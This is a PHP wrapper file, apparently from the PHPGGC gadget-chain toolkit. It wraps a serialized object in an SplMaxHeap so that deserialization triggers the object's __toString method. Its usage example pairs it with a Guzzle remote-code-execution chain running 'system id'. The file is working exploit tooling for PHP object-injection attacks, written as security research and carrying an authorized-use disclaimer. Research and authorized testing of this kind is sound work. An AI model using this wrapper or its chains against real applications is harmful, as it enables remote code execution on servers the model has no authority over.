<?php

/*

About this wrapper:

This wrapper allows you to invoke the `__toString` method of an arbitrary object.

This happens because the `SplMaxHeap` class, in its unserialization process, uses comparison. [It has been implemented incorrectly.]

We insert a string ("") and an object, the comparison invokes `__toString` method of the object. 

It is provided for educational purposes. Use it only on systems you own or are explicitly authorized to test.

This issue has already been reported to the PHP team. (https://github.com/php/php-src/issues/25884)

PoC (https://3v4l.org/kPuBH#veol)

----------------------------------------------------------------------------------------------

Implemented by: Mirhossein Rahmani (mir-hossein)

----------------------------------------------------------------------------------------------

Usage:
./phpggc [...] -w wrappers/ImmediateTostring-SplMaxHeap.php

Example:
./phpggc guzzle/rce4 system id -w wrappers/ImmediateTostring-SplMaxHeap.php

*/

function process_object($object)
{
  if (PHP_VERSION_ID < 80500) {
    exit("(Un)Serialization of the SplMaxHeap, SplMinHeap and SplPriorityQueue classes is supported only for PHP >= 8.5.0");
  }
  
  $max_heap_object = new \SplMaxHeap();
  $max_heap_object->insert("");
  $max_heap_object->insert($object);
  
  return $max_heap_object;
}